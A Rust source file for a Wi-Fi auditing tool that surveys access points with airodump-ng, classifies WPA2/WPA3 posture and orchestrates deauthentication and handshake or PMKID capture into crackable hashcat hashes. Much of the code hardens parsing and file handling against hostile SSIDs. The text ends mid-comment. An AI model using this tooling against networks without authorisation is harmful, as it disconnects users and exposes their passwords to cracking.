//! wifi-audit - recon, feasibility verdict, then a menu of what actually applies.
//!
//! Port of bin/wifi-audit-menu.sh. The shell version kept failing on the same three
//! things, which is what this exists to fix:
//!   * ESSID parsing by comma position, when SSIDs may contain commas and airodump
//!     does not quote the field (a hostile "YOURSSID,evil" AP became the pinned target)
//!   * file creation as root with predictable names through shell redirection
//!   * two copies of the same scoping logic drifting apart
//! Here those are functions with tests, and the compiler is the second opinion.
//!
//! Everything that actually touches the radio is still an external binary - airodump,
//! hcxdumptool, aireplay, wash, tshark - invoked by name. Rust orchestrates; it does
//! not pretend to speak 802.11.
//!
//! TWO RADIO BACKENDS (see `native.rs` for the reasoning):
//!   guest  - the original Linux path above, as root, typically in the UTM Kali guest.
//!   native - macOS without root or a VM: Kismet's userspace `uwifi` runs the Linux mt76x2u
//!            driver on libusb, giving monitor capture AND frame injection on the MT7612U.
//!            Verified on hardware 2026-11-29: a deauth burst deassociated a real client and the
//!            reconnect was captured into a hashcat 22000 hash on the same machine.
//!            Native deliberately does NOT do PMKID: the injection primitive is proven, the
//!            RSNXE frame is not, and a wrong KDE is indistinguishable from a hardened AP.
//! The backend is chosen, not requested: native on macOS when uwifi and its firmware are found,
//! otherwise the Linux path - so existing usage is unchanged. `$WIFI_AUDIT_BACKEND=guest|native`
//! overrides, `$WIFI_AUDIT_COUNTRY` sets the regulatory code, and the station to deauth arrives on
//! stdin like the guest path. No new flags, because the GUI is the primary caller and two ways to
//! say one thing is two ways to drift apart. The one card has one owner: if another userspace driver
//! holds it, every native call
//! fails with an EACCES that looks like a permission problem, so `native::contention` names the
//! owning process before any radio work starts.
//!
//! SECURITY POSTURE, stated so the next reader does not re-litigate it. Hardening is
//! frozen; ten automated review rounds produced real fixes (parser column semantics,
//! fail-open verdicts, an inverted PMF bit, argv construction, root scratch placement,
//! terminal sanitisation) and the residual is deliberate:
//!   * external tools take pathnames, so work-dir operations cannot be pinned to an
//!     open fd with openat/O_NOFOLLOW. Mitigated by putting root's scratch under a
//!     root-owned, non-writable chain (/run) and re-verifying ancestry before writes.
//!   * the threat model is a LOCAL attacker on a single-user Kali VM. If that changes,
//!     the right answer is bare metal, not more checks in this file.

use std::collections::BTreeSet;
use std::env;
use std::fs::{self, DirBuilder, OpenOptions};
use std::io::{self, Write};
// PermissionsExt is used only by the test module (Permissions::from_mode); cargo build
// does not compile #[cfg(test)] code, so it warns as unused there. Keep it, allow it.
#[allow(unused_imports)]
use std::os::unix::fs::{DirBuilderExt, MetadataExt, OpenOptionsExt, PermissionsExt};
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
use std::thread::sleep;
use std::time::Duration;

mod native;

// ----------------------------------------------------------------- model

#[derive(Debug, Clone, PartialEq)]
pub struct Ap {
    pub bssid: String, // lowercase, colon-separated
    pub channel: u32,
    pub privacy: String,
    pub cipher: String,
    pub akm: String,
    // Raw, un-collapsed AKM column text (e.g. "PSK/SAE"). `akm` is the fixed_token
    // single-suite value; transition mode collapses there and loses the WPA3 half.
    pub raw_akm: String,
    pub signal: Option<i32>,
    pub essid: String,
}

/// The authentication posture, as the AP advertises it. Three things the tool used to
/// blur together: plain WPA2, pure WPA3-SAE, and the WPA2/WPA3 transition mode that is
/// the interesting one (both are offered, so the WPA2 side is still offline-crackable and
/// still downgradeable by a rogue). Unknown is the fail-closed default: no AKM data, or
/// an AKM we cannot read, authorises nothing.
#[derive(Clone, Copy, PartialEq, Debug)]
pub enum Akm {
    PsK,        // WPA2-Personal only (00-0F-AC:2)
    Sae,        // WPA3-Personal only (00-0F-AC:8/9) - no offline capture
    Transition, // PSK and SAE both advertised - WPA2 fallback is live
    Eap,        // 802.1X / enterprise (00-0F-AC:1 etc.) - no shared PSK
    Open,       // no authentication
    Unknown,
}

/// Classify the airodump AKM column (field 7). Matches on the *whole* column, not the
/// first suite, so "PSK/SAE" is Transition rather than collapsing to "PSK". Input is
/// air-borne attacker bytes; it is only ever tested with case-insensitive substring
/// membership against a fixed suite vocabulary, never interpolated or executed.
pub fn classify_akm(col: &str) -> Akm {
    let u = col.to_ascii_uppercase();
    // Order matters: a compound "PSK/SAE" must be Transition, and the SAE and PSK tokens
    // must be tested as substrings of the SAME column (this field only - never the ESSID).
    let sae = u.contains("SAE");
    let psk = u.contains("PSK");
    // FT variants: FT+PSK is still the PSK suite; FT+SAE is still SAE. MGT/1X is enterprise.
    let eap = u.contains("MGT") || u.contains("802.1X") || u.contains("EAP");
    if sae && psk {
        Akm::Transition
    } else if sae {
        Akm::Sae
    } else if psk {
        Akm::PsK
    } else if eap {
        Akm::Eap
    } else if u.contains("OPN") || u.contains("OPEN") || u.contains("NONE") {
        Akm::Open
    } else {
        Akm::Unknown
    }
}

/// One decoded RSN AKM suite list. `unknown` means a suite selector we could not place in
/// the table was seen - which is NEVER treated as "not SAE", because inferring absence from a
/// number we do not understand is the exact fail-open the PMF-bit inversion taught us.
#[derive(Clone, Copy, PartialEq, Debug, Default)]
pub struct Suites {
    pub psk: bool,
    pub sae: bool,
    pub eap: bool,
    pub owe: bool,
    pub unknown: bool,
}

/// Parse tshark's `wlan.rsn.akms` value. Verified against tshark 4.6.10 `-T fields -e`:
/// it renders each AKM suite selector as a DECIMAL integer equal to `(OUI << 8) | type`
/// (00-0f-ac:8 SAE -> 1027080; 00-0f-ac:2 PSK -> 1027074), and multiple suites comma-joined
/// ("1027080,1027074"). It is NOT the "00-0f-ac:8" string the field shows in the GUI - coding
/// against that string was a silent no-op (the reviewer's dead-control class). So we decode
/// the integer here: OUI = v>>8, selector = v&0xff, and the selector only means what the IEEE
/// table says when the OUI is exactly 00-0F-AC. Foreign OUIs reuse the number space (e.g.
/// Wi-Fi Alliance 00-50-F2 legacy WPA), so they are `unknown`, never a guessed psk/sae.
pub fn akm_suites(field: &str) -> Suites {
    let mut s = Suites::default();
    for tok in field.split(|c| c == ',' || c == ' ' || c == ';' || c == '/' || c == '\t') {
        let t = tok.trim();
        if t.is_empty() {
            continue;
        }
        let v: u32 = match t.parse() {
            Ok(v) => v,
            // a non-numeric rendering we did not anticipate -> unknown, never a guess
            Err(_) => {
                s.unknown = true;
                continue;
            }
        };
        let oui = v >> 8;
        let sel = (v & 0xff) as u32;
        if oui != 0x000f_ac {
            s.unknown = true;
            continue;
        }
        match sel {
            2 | 4 | 6 | 19 | 20 => s.psk = true, // PSK, FT-PSK, PSK-SHA256/384, FT-PSK-SHA256
            8 | 9 | 24 | 25 => s.sae = true,      // SAE, FT-SAE, SAE group-dependent (SHA-384)
            18 => s.owe = true,                   // Opportunistic Wireless Encryption
            1 | 3 | 7 | 10 | 11 | 12 | 13 | 14 | 15 | 16 | 17 | 22 | 23 => {
                s.eap = true // 802.1X family, FT variants, Suite-B
            }
            _ => s.unknown = true, // anything not confidently placed -> unknown, NOT "no SAE"
        }
    }
    s
}

/// Fold a decoded suite set into a posture. Order is deliberately conservative: SAE always
/// outranks an unrecognised suite, and PSK is only asserted when nothing unrecognised was
/// present that could have been an unlisted SAE variant.
pub fn suites_to_akm(s: Suites) -> Akm {
    if s.sae && s.psk {
        Akm::Transition
    } else if s.sae {
        Akm::Sae
    } else if s.psk {
        if s.unknown {
            Akm::Unknown
        } else {
            Akm::PsK
        }
    } else if s.unknown {
        Akm::Unknown
    } else if s.eap {
        Akm::Eap
    } else if s.owe {
        Akm::Open
    } else {
        Akm::Unknown
    }
}

/// AKM posture plus, when it cannot be trusted, the reason.
#[derive(Clone, PartialEq, Debug)]
pub enum Akd {
    Confident(Akm),
    /// fallback posture (may be Unknown) + why the verdict is UNVERIFIED
    Unverified(Akm, String),
}

impl Akd {
    fn akm(&self) -> Akm {
        match self {
            Akd::Confident(a) => *a,
            Akd::Unverified(a, _) => *a,
        }
    }
}

/// Decide the AKM from the airodump column AND every RSN AKM decode in the window.
///
/// This replaces the earlier `resolve_akm`, which let a SINGLE frame's decode override the
/// survey unconditionally - a fail-open: one spoofed beacon carrying the target's MAC could
/// flip the posture. Now:
///   * a failed tshark pass is LOUD (Unverified), not a silent CSV fallback, so the
///     cross-check cannot dead-code itself into looking like it ran (the no-op-control trap);
///   * all captured frames must agree with each other;
///   * the agreed decode must also agree with airodump's column; a contradiction is reported
///     as a possible rogue/spoofed BSSID and goes UNVERIFIED rather than picking a winner.
pub fn akm_check(csv_col: &str, rsn_lines: &[&str], decoder_failed: bool, decoder_err: &str) -> Akd {
    let csv = classify_akm(csv_col);

    if decoder_failed {
        return Akd::Unverified(Akm::Unknown, format!("RSN AKM decode failed (tshark: {})", sanitize(decoder_err)));
    }

    let mut acc: Option<Akm> = None;
    let mut conflict = false;
    let mut seen = false;
    for line in rsn_lines {
        if line.trim().is_empty() {
            continue;
        }
        let suites = akm_suites(line);
        if suites == Suites::default() {
            continue; // frame carried no parseable AKM (e.g. a probe with no RSN IE)
        }
        seen = true;
        let a = suites_to_akm(suites);
        match acc {
            None => acc = Some(a),
            Some(p) if p != a => conflict = true,
            Some(_) => {}
        }
    }

    if conflict {
        return Akd::Unverified(Akm::Unknown, "RSN AKM frames disagree across beacons/probes - possible spoofed or rogue BSSID".into());
    }
    match acc {
        Some(a) => {
            // frames agree internally; now check them against the airodump column
            if csv != Akm::Unknown && csv != a {
                Akd::Unverified(Akm::Unknown, format!("airodump column ({:?}) contradicts the RSN IE ({:?}) - refusing to pick a winner", csv, a))
            } else {
                Akd::Confident(a)
            }
        }
        // RSN decode ran clean but this BSSID never advertised a parseable RSN AKM in the
        // window: fall back to the column, but flag that the cross-check saw nothing to confirm
        None if seen => Akd::Unverified(Akm::Unknown, "captured RSN AKM frames were all unrecognised".into()),
        None => Akd::Unverified(csv, "no RSN AKM IE captured in the window - posture from the airodump column only".into()),
    }
}

#[derive(Debug, Clone, PartialEq)]
pub enum Resolution {
    Unique(String),
    None,
    Multiple(Vec<String>),
}

/// aa:bb:cc:dd:ee:ff or aabbccddeeff -> lowercase colon form, or None.
pub fn normalize_mac(input: &str) -> Option<String> {
    let raw: String = input.trim().chars().filter(|c| *c != ':' && *c != '-').collect();
    if raw.len() != 12 || !raw.chars().all(|c| c.is_ascii_hexdigit()) {
        return None;
    }
    let lower = raw.to_lowercase();
    let mut out = String::with_capacity(17);
    for (i, b) in lower.as_bytes().iter().enumerate() {
        if i > 0 && i % 2 == 0 {
            out.push(':');
        }
        out.push(*b as char);
    }
    Some(out)
}

fn mac_nocolon(mac: &str) -> String {
    mac.replace(':', "").to_lowercase()
}

/// Security attributes come from FIXED columns. The first draft scanned every field,
/// so an AP naming itself "SAE" supplied akm=="SAE" from its ESSID and the verdict
/// ruled out PMKID capture on a network that was never WPA3. Attacker-controlled
/// content must never populate the fields that gate an attack.
fn fixed_token(field: &str, set: &[&str]) -> String {
    let t = field.trim();
    if set.contains(&t) {
        return t.to_string();
    }
    // airodump writes compound values in these columns ("WPA2/WPA3", "PSK/SAE").
    // Matching is still confined to THIS column - never to another field's bytes.
    for s in set {
        if t.contains(s) {
            return (*s).to_string();
        }
    }
    String::new()
}

/// One predicate for "this character must never reach a terminal or a record boundary",
/// so sanitize() and the ESSID rejection cannot drift apart. Covers C0/C1 + DEL, the
/// zero-width and bidi controls, line/paragraph separators, and the BOM. A lone
/// U+202E (RIGHT-TO-LEFT OVERRIDE) is enough to make a hostile ESSID print as something
/// other than what it is on your terminal.
fn is_untrusted_ch(c: char) -> bool {
    let u = c as u32;
    u < 0x20
        || (0x7f..=0x9f).contains(&u)
        || (0x200b..=0x200f).contains(&u)
        || (0x202a..=0x202e).contains(&u)
        || u == 0x2028
        || u == 0x2029
        || (0x2066..=0x2069).contains(&u)
        || u == 0xfeff
        || (0xfff9..=0xfffb).contains(&u)
}

pub fn sanitize(s: &str) -> String {
    s.chars().map(|c| if is_untrusted_ch(c) { '.' } else { c }).collect()
}

/// Re-check the work dir before every write. The full fix (openat/mkdirat against a
/// pinned fd) is not available to external tools that take pathnames, so this is the
/// honest partial: refuse if it became a symlink, changed owner, or lost its 0700.
fn verify_work_dir(w: &Path) -> Result<(), String> {
    let md = fs::symlink_metadata(w).map_err(|e| format!("work dir {}: {e}", w.display()))?;
    if md.file_type().is_symlink() {
        return Err(format!("work dir {} became a symlink", w.display()));
    }
    if !md.is_dir() {
        return Err(format!("work dir {} is not a directory", w.display()));
    }
    if md.uid() != uid() {
        return Err(format!("work dir {} is now owned by uid {}", w.display(), md.uid()));
    }
    if md.mode() & 0o777 != 0o700 {
        return Err(format!("work dir {} now has mode {:o}", w.display(), md.mode() & 0o777));
    }
    // ancestry too, not just the leaf: a writable intermediate is the same race
    check_private_ancestry(w)
}


// ----------------------------------------------------------------- airodump CSV

/// Parse one AP-section row. The ESSID is reconstructed from the ID-length column, not
/// from a comma position: SSIDs may legally contain commas, and airodump leaves them
/// unquoted, so field N is not the ESSID. Trailing spaces inside ID-length are
/// meaningful and are preserved; padding outside it is not.
pub fn parse_ap_row(line: &str) -> Option<Ap> {
    let fields: Vec<&str> = line.split(',').collect();
    if fields.len() < 14 {
        return None;
    }
    let bssid = normalize_mac(fields[0])?;
    let idlen: usize = fields[12].trim().parse().ok()?;
    if idlen > 32 {
        return None; // impossible SSID length: do not trust this row at all
    }
    // The Key column is only "the last field" if the row actually ends with its
    // separator. Inferring it from the field count alone silently eats the tail of an
    // SSID when the column is absent.
    if fields.len() < 14 {
        return None;
    }
    let end = if line.ends_with(',') { fields.len() - 1 } else { fields.len() };
    if end <= 13 {
        return None;
    }
    // Take EVERYTHING from the ESSID column to end of row - including the Key column -
    // and let ID-length decide where the SSID stops. Trying to drop "the last field"
    // first is what made the real airodump rows fail: its empty Key column is written
    // as ", " (a trailing space), so the row does not end with a comma and the field
    // count lies about where the ESSID ends.
    let _ = end;
    let joined = fields[13..].join(",");
    let trimmed = joined.strip_prefix(' ').unwrap_or(&joined); // airodump pads by one
    let bytes = trimmed.as_bytes();
    // Consistency, not truncation. The byte just past ID-length must be padding or the
    // column separator; anything else means the row's ID-length disagrees with what was
    // rendered, and truncating would turn "LAB_WIFI_ROUTER_2.4evil" (idlen 19) into a
    // match for the victim SSID.
    if bytes.len() < idlen {
        return None;
    }
    if let Some(&b) = bytes.get(idlen) {
        if b != b' ' && b != b',' {
            return None;
        }
    }
    let essid = String::from_utf8_lossy(&bytes[..idlen]).into_owned();
    // An SSID is 0-32 octets and may legally contain a newline, which would mint a
    // second AP record out of the tail of this one, or bidi controls that would spoof
    // the terminal. Same predicate as sanitize(), so the two cannot disagree.
    if essid.chars().any(is_untrusted_ch) {
        return None;
    }

    Some(Ap {
        bssid,
        channel: fields[3].trim().parse().unwrap_or(0),
        privacy: fixed_token(fields.get(5).unwrap_or(&""), &["WPA2", "WPA3", "WPA", "OPN", "WEPA", "OPEN"]),
        cipher: fixed_token(fields.get(6).unwrap_or(&""), &["CCMP", "TKIP", "WRD", "WEP104", "NONE"]),
        akm: fixed_token(fields.get(7).unwrap_or(&""), &["PSK", "SAE", "EAP", "none", "MGT"]),
        // keep the compound value so transition mode survives into the verdict
        raw_akm: fields.get(7).map(|s| s.trim().to_string()).unwrap_or_default(),
        signal: fields.get(8).and_then(|f| f.trim().parse::<i32>().ok()),
        essid,
    })
}

/// Returns (APs, station rows as (client_mac, bssid)).
pub fn parse_airodump_csv(text: &str) -> (Vec<Ap>, Vec<(String, String)>) {
    let mut aps = Vec::new();
    let mut stas = Vec::new();
    let (mut in_ap, mut in_sta) = (false, false);
    for line in text.lines() {
        let t = line.trim_end_matches(['\r']);
        if t.starts_with("BSSID,") {
            in_ap = true;
            in_sta = false;
            continue;
        }
        if t.starts_with("Station MAC,") {
            in_sta = true;
            in_ap = false;
            continue;
        }
        if t.trim().is_empty() {
            in_ap = false;
            continue;
        }
        if in_ap {
            if let Some(ap) = parse_ap_row(t) {
                aps.push(ap);
            }
        } else if in_sta {
            let f: Vec<&str> = t.split(',').collect();
            if let (Some(mac), Some(b)) = (f.first(), f.get(5)) {
                if let (Some(m), Some(bb)) = (normalize_mac(mac), normalize_mac(b)) {
                    stas.push((m, bb));
                }
            }
        }
    }
    (aps, stas)
}

pub fn resolve(aps: &[Ap], want: &str) -> Resolution {
    let hits: BTreeSet<String> = aps.iter().filter(|a| a.essid == want).map(|a| a.bssid.clone()).collect();
    match hits.len() {
        0 => Resolution::None,
        1 => Resolution::Unique(hits.into_iter().next().unwrap()),
        n => {
            eprintln!("'{want}' matches {n} BSSIDs - refusing to guess which one is yours:");
            for h in &hits {
                eprintln!("  {h}");
            }
            eprintln!("Re-run with --bssid <MAC>.");
            Resolution::Multiple(hits.into_iter().collect())
        }
    }
}

// ----------------------------------------------------------------- hashcat 22000

/// Field 3 (0-based) of a 22000 line is the AP MAC, colon-free and lowercase, for both
/// WPA*01* (PMKID) and WPA*02* (EAPOL) records. Anything else is another network's
/// crackable material and must not be persisted under our target's name.
pub fn scope_22000(text: &str, ap_mac: &str) -> Vec<String> {
    let want = mac_nocolon(ap_mac);
    text.lines()
        .filter(|l| l.starts_with("WPA*"))
        .filter(|l| l.split('*').nth(3).map(|f| f.to_lowercase() == want).unwrap_or(false))
        .map(|l| l.to_string())
        .collect()
}

// ----------------------------------------------------------------- JSON (machine read)

/// Escape a string for JSON *content* (the part between quotes). A hostile ESSID is
/// air-borne attacker bytes and must never break out of its quoted value to inject JSON
/// structure: quote, backslash, every control byte (0x00-0x1f) and DEL are escaped.
/// Printable UTF-8 passes through raw (JSON allows it); the parser already made the field
/// lossy-valid UTF-8. Without this, an AP named `x","admin":1` would forge a field.
pub fn json_escape(s: &str) -> String {
    let mut o = String::with_capacity(s.len() + 2);
    for c in s.chars() {
        match c {
            '"' => o.push_str("\\\""),
            '\\' => o.push_str("\\\\"),
            '\n' => o.push_str("\\n"),
            '\r' => o.push_str("\\r"),
            '\t' => o.push_str("\\t"),
            '\u{8}' => o.push_str("\\b"),
            '\u{c}' => o.push_str("\\f"),
            c if (c as u32) < 0x20 || c == '\u{7f}' => o.push_str(&format!("\\u{:04x}", c as u32)),
            c => o.push(c),
        }
    }
    o
}

/// One AP as a JSON object. `bssid` is normalize_mac-validated hex (safe literal);
/// `privacy`/`cipher`/`akm` are fixed_token outputs (a constrained vocabulary). `raw_akm`
/// is the raw AKM column and is NOT control-validated at parse time the way the ESSID is,
/// so it is neutralised with sanitize() (the file's own is_untrusted_ch predicate) BEFORE
/// json_escape - otherwise a bidi/zero-width/BOM byte would cross the JSON record boundary
/// raw, which the display and ESSID paths refuse to allow. Sanitize kills the untrusted set;
/// json_escape then handles the structural quote/backslash a hostile AKM could still contain.
pub fn ap_to_json(a: &Ap, cl: &[String]) -> String {
    let sig = match a.signal { Some(v) => v.to_string(), None => "null".to_string() };
    // client MACs are normalize_mac output (validated hex, safe literal); count is derived so
    // they cannot disagree. The GUI needs the MACs to issue a UNICAST deauth (broadcast is
    // refused by the tool and would drop the operator's own uplink).
    let macs: Vec<String> = cl.iter().map(|m| format!("\"{}\"", m)).collect();
    format!(
        "{{\"bssid\":\"{}\",\"channel\":{},\"privacy\":\"{}\",\"cipher\":\"{}\",\"akm\":\"{}\",\"raw_akm\":\"{}\",\"signal\":{},\"essid\":\"{}\",\"clients\":{},\"clients_macs\":[{}]}}",
        a.bssid, a.channel,
        json_escape(&a.privacy), json_escape(&a.cipher),
        json_escape(&a.akm), json_escape(&sanitize(&a.raw_akm)),
        sig, json_escape(&a.essid), cl.len(), macs.join(",")
    )
}

/// Full survey as `{"aps":[...]}`. Client list = stations whose BSSID column equals this AP,
/// using the same association join the interactive view relies on.
pub fn aps_to_json(aps: &[Ap], stas: &[(String, String)]) -> String {
    let items: Vec<String> = aps.iter().map(|a| {
        let cl: Vec<String> = stas.iter().filter(|(_, b)| *b == a.bssid).map(|(m, _)| m.clone()).collect();
        ap_to_json(a, &cl)
    }).collect();
    format!("{{\"aps\":[{}]}}", items.join(","))
}

// ----------------------------------------------------------------- filesystem

/// Owner-only, never through an existing path or a symlink, never a predictable name.
pub fn write_secure(path: &Path, bytes: &[u8]) -> io::Result<()> {
    let mut f = OpenOptions::new()
        .write(true)
        .create_new(true)
        .mode(0o600)
        .open(path)?;
    f.write_all(bytes)?;
    f.flush()?;
    Ok(())
}

/// Where captures go when the operator did not say. macOS keeps per-application data under
/// `~/Library/Application Support/<app>`; putting them in `~/captures` scatters a security tool's
/// most sensitive output into the home directory, where the user neither expects nor looks for it.
///
/// The directory is created (0700) by `ensure_out` before anything is written to it. It did not used
/// to be, and the failure that produced was reported as `refusing --out: '…' is not a directory`:
/// accurate about the filesystem, useless as an instruction.
pub fn default_out() -> PathBuf {
    let home = PathBuf::from(env::var("HOME").unwrap_or_else(|_| ".".into()));
    if env::consts::OS == "macos" {
        home.join("Library")
            .join("Application Support")
            .join("Wi-Fi Audit")
            .join("Captures")
    } else {
        home.join("captures")
    }
}

/// Create the capture directory if it is not there yet, WITHOUT ever changing a directory that
/// already existed.
///
/// The first version did `create_dir_all` then `set_permissions(0700)` on an operator-supplied path,
/// before any validation. Two ways that is worse than the bug it was fixing:
///
/// * `set_permissions` follows symlinks, so a `--out` whose leaf is a link to some other directory
///   gets THAT directory chmodded - the tool would be reaching outside the path it was given, through
///   a link it never checked, and had no business changing anything it did not create.
/// * Silently forcing 0700 on a pre-existing world-writable directory makes the `check_outdir`
///   refusal disappear. The operator would never learn that the location they chose is unsafe; the
///   tool would just quietly rearrange somebody's permissions and carry on.
///
/// So: validate first, create only what is missing, one component at a time, refusing a symlink or a
/// foreign-writable component at each step, and never touch the mode of something that already
/// existed - `check_outdir` judges that, and refuses it if it is wrong.
pub fn ensure_out(dir: &Path) -> Result<(), String> {
    // Already there: not ours to modify. check_outdir judges its ownership and mode next.
    match fs::symlink_metadata(dir) {
        Ok(md) => {
            if md.file_type().is_symlink() {
                return Err(format!("'{}' is a symlink", dir.display()));
            }
            if !md.is_dir() {
                return Err(format!("'{}' is not a directory", dir.display()));
            }
            return Ok(());
        }
        Err(_) => {}
    }
    // Find how much of the path is missing, refusing a symlink anywhere along the existing part.
    let mut missing: Vec<PathBuf> = Vec::new();
    let mut cur = dir.to_path_buf();
    loop {
        let parent = match cur.parent() {
            Some(p) if !p.as_os_str().is_empty() => p.to_path_buf(),
            _ => return Err(format!("cannot find an existing parent of {}", dir.display())),
        };
        match fs::symlink_metadata(&cur) {
            Ok(md) if md.is_dir() && !md.file_type().is_symlink() => break,
            Ok(md) if md.file_type().is_symlink() => {
                return Err(format!("{} is a symlink, not a directory", cur.display()));
            }
            Ok(_) => return Err(format!("{} exists and is not a directory", cur.display())),
            Err(_) => {
                missing.push(cur.clone());
                cur = parent;
            }
        }
    }
    // The existing part must be safe to create underneath: a component writable by anyone else lets
    // another user swap the directory we are about to make for a symlink or a link of their own.
    //
    // TWO chains are checked, because they are not the same set of directories.
    // `check_private_ancestry` canonicalizes first, so it inspects the RESOLVED chain - and on macOS
    // `/var` and `/etc` are links, so that is the right thing to judge for permissions. But creation
    // happens along the LEXICAL path, which can pass through a directory owned by somebody else,
    // mode 777, on its way to the symlink that resolves into a private place. Checking only the
    // resolved chain would let the tool create underneath that directory anyway.
    check_private_ancestry(&cur).map_err(|e| format!("cannot create {}: {e}", dir.display()))?;
    check_lexical_ancestry(&cur).map_err(|e| format!("cannot create {}: {e}", dir.display()))?;
    // Create from the canonicalized prefix, not from the operator's string: the chain that was
    // checked and the chain that is used have to be the same chain.
    let base = fs::canonicalize(&cur).map_err(|e| format!("{}: {e}", cur.display()))?;
    let names: Vec<&std::ffi::OsStr> = missing
        .iter()
        .rev()
        .filter_map(|p| p.file_name())
        .collect();
    if names.len() != missing.len() {
        return Err(format!("{} has a component with no name", dir.display()));
    }
    let mut built = base;
    for name in &names {
        built = built.join(name);
        DirBuilder::new().mode(0o700).create(&built)
            .map_err(|e| format!("cannot create {}: {e}", built.display()))?;
        // mkdir's mode is masked by umask, so set it explicitly on what we created. Re-read with
        // symlink_metadata first: if the entry is no longer the directory we made, stop. The window
        // between that check and the chmod is only open to a uid that can write in the parent - and
        // both ancestry checks above just established that is only us.
        let md = fs::symlink_metadata(&built).map_err(|e| format!("{}: {e}", built.display()))?;
        if md.file_type().is_symlink() || !md.is_dir() {
            return Err(format!("{} was not created as a real directory", built.display()));
        }
        fs::set_permissions(&built, fs::Permissions::from_mode(0o700))
            .map_err(|e| format!("cannot set 0700 on {}: {e}", built.display()))?;
        // Continue from what is now on disk, resolved, so a component that turns out to be a link is
        // followed once, deliberately, and the next mkdir lands where the checks said it would.
        built = fs::canonicalize(&built).map_err(|e| format!("{}: {e}", built.display()))?;
    }
    Ok(())
}

/// Walk the LEXICAL parents and require each to be a directory nobody but root or us can write into.
/// Unlike `check_private_ancestry` this does not canonicalize - its whole job is to notice that the
/// string the operator gave passes through somebody else's writable directory. SUDO_UID is accepted,
/// as in `check_outdir`, because the operator's own home is the normal case under sudo.
fn check_lexical_ancestry(p: &Path) -> Result<(), String> {
    let me = uid();
    let sudo_uid: u32 = env::var("SUDO_UID").ok().and_then(|v| v.parse().ok()).unwrap_or(me);
    let mut cur = Some(p);
    while let Some(d) = cur {
        // metadata() follows a link here on purpose: what matters is who can write in the directory
        // the path actually goes through. A link that is itself planted in a private directory cannot
        // be swapped by anyone else, so resolving it is safe.
        let md = match fs::metadata(d) {
            Ok(m) => m,
            // A missing component above the point we stopped at is not possible (we stopped at the
            // first existing one); anything else is a refusal, not a pass.
            Err(e) => return Err(format!("cannot stat {}: {e}", d.display())),
        };
        if !md.is_dir() {
            return Err(format!("{} is not a directory", d.display()));
        }
        if md.mode() & 0o022 != 0 {
            return Err(format!("{} writable beyond its owner (mode {:o})", d.display(), md.mode() & 0o777));
        }
        if md.uid() != 0 && md.uid() != me && md.uid() != sudo_uid {
            return Err(format!("{} owned by uid {}", d.display(), md.uid()));
        }
        cur = d.parent();
    }
    Ok(())
}

/// Is this directory safe for root to write credential material into?
/// The pre-plant race this protects against needs write access to some component,
/// so trust is decided by who can write, not by whether symlinks exist (/var is a
/// symlink on macOS and in many containers, and refusing all links is useless).
pub fn check_outdir(dir: &Path) -> Result<PathBuf, String> {
    let md = fs::symlink_metadata(dir).map_err(|_| format!("'{}' is not a directory", dir.display()))?;
    if md.file_type().is_symlink() {
        return Err(format!("'{}' is a symlink", dir.display()));
    }
    let canon = fs::canonicalize(dir).map_err(|e| format!("cannot resolve '{}': {e}", dir.display()))?;
    let me = uid();
    // When invoked through sudo, the operator's real uid is SUDO_UID, and a --out under
    // their home is owned by THEM, not by root. Refusing that is a false negative: the
    // whole point is to hand the capture back to them. (The bash version allowed it;
    // the first Rust port dropped it and refused /home/kali/captures outright.)
    let sudo_uid: u32 = env::var("SUDO_UID").ok().and_then(|v| v.parse().ok()).unwrap_or(me);
    let mut cur = Some(canon.as_path());
    while let Some(p) = cur {
        let m = fs::metadata(p).map_err(|e| format!("cannot stat {}: {e}", p.display()))?;
        if m.mode() & 0o022 != 0 {
            return Err(format!("component writable beyond its owner: {} (mode {:o})", p.display(), m.mode() & 0o7777));
        }
        if m.uid() != 0 && m.uid() != me && m.uid() != sudo_uid {
            return Err(format!("component owned by uid {}, not root, you, or the sudo user: {}", m.uid(), p.display()));
        }
        cur = p.parent();
    }
    Ok(canon)
}

// ----------------------------------------------------------------- process helpers

/// Build (program, argv) for a call. Pure and unit-tested, because the first draft of
/// this helper prepended the program name into argv in the no-timeout branch as well,
/// so it ran "airmon-ng airmon-ng start wlan0" and every zero-timeout call failed
/// silently. A timeout wraps as: timeout -k 2 N <program> <args...>
fn argv_for(program: &str, args: &[&str], timeout_secs: u64) -> (String, Vec<String>) {
    if timeout_secs == 0 {
        return (program.to_string(), args.iter().map(|a| a.to_string()).collect());
    }
    let mut v = vec!["-k".to_string(), "2".to_string(), timeout_secs.to_string(), program.to_string()];
    v.extend(args.iter().map(|a| a.to_string()));
    ("timeout".to_string(), v)
}

fn run(program: &str, args: &[&str], timeout_secs: u64) -> (String, String) {
    let (prog, argv) = argv_for(program, args, timeout_secs);
    match Command::new(&prog).args(&argv).output() {
        Ok(o) => (String::from_utf8_lossy(&o.stdout).into_owned(), String::from_utf8_lossy(&o.stderr).into_owned()),
        Err(e) => (String::new(), format!("cannot run {prog}: {e}")),
    }
}

/// airodump-ng does not exit on SIGTERM (it leaves a defunct child and keeps going);
/// SIGINT is its own shutdown path and the only one that flushes the CSV.
fn survey(mon: &str, secs: u64, band: &str, csv_base: &str) -> io::Result<()> {
    let mut child = Command::new("airodump-ng")
        .args(["--output-format", "csv", "-w", csv_base, "--band", band, mon])
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .spawn()?;
    sleep(Duration::from_secs(secs));
    let pid = child.id().to_string();
    let _ = Command::new("kill").args(["-INT", &pid]).status();
    sleep(Duration::from_secs(2));
    if Command::new("kill").args(["-0", &pid]).status().map(|s| s.success()).unwrap_or(false) {
        let _ = Command::new("kill").args(["-KILL", &pid]).status();
    }
    let _ = child.wait();
    Ok(())
}

/// airmon-ng check kill stops NetworkManager. In a VM the DHCP lease then expires with
/// nothing left to renew it and the guest goes dark mid-audit - which cost an SSH
/// session once already. Call this on every exit path after the kill.
fn restore_network(was_running: bool) {
    if !was_running {
        return;
    }
    let _ = run("systemctl", &["start", "NetworkManager"], 0);
    let iface = Command::new("sh").args(["-c", "ip route 2>/dev/null | awk '/default/{print $5; exit}'"])
        .output().map(|o| String::from_utf8_lossy(&o.stdout).trim().to_string()).unwrap_or_default();
    if !iface.is_empty() {
        let _ = run("dhclient", &["-1", "-q", &iface], 30);
    }
}

/// A parent is only safe to create children in if EVERY ancestor up to / is owned by
/// root or by us and writable by nobody else. Checking only the immediate parent is not
/// enough: an attacker who can write /home or /srv can swap the directory underneath it,
/// which is the same rename race with one more step.
/// Follows symlinks deliberately - /run is a symlink to /var/run on many systems, and
